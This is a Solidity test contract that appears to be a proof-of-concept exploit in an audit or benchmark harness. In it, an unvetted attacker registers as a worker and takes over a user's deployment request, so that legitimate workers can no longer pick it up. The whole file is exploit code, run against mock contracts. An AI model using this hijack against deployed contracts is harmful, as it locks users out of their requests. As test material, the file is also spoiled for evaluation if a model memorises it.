// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9120_L07b2b3_r4 is ExhibitHarness {
    address user = makeAddr("user");
    address legitWorker = makeAddr("legitWorker");
    address freshWorker = makeAddr("freshWorker");
    address attacker;

    function _setup() internal {
        attacker = makeAddr("attacker");
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 10e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 5e18);
        mockToken.mint(user, 1_000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(attacker);
    }

    function _createAgent(bytes32 pid) internal returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithToken(pid, "proposal", address(0), "https://server", address(mockToken));
    }

    function exploit() internal override {
        _setup();

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 rid1 = _createAgent(pid1);
        bytes32 rid2 = _createAgent(pid2);

        // probe 1: a legitimate worker picks up the open request 1 (normal flow succeeds)
        vm.prank(legitWorker);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid1, rid1)
        );
        assertTrue(okBefore, "probe1: legit pickup failed");

        // attack: unvetted attacker registers as worker and hijacks request 2
        vm.prank(attacker);
        blueprint.setWorkerPublicKey("pk");
        vm.prank(attacker);
        assertTrue(blueprint.submitDeploymentRequest(pid2, rid2), "attacker pickup failed");

        // probe 2: a fresh legitimate worker can no longer pick up request 2 (stuck forever)
        vm.prank(freshWorker);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid2, rid2)
        );
        assertFalse(okAfter, "hijacked request still pickable");
    }
}

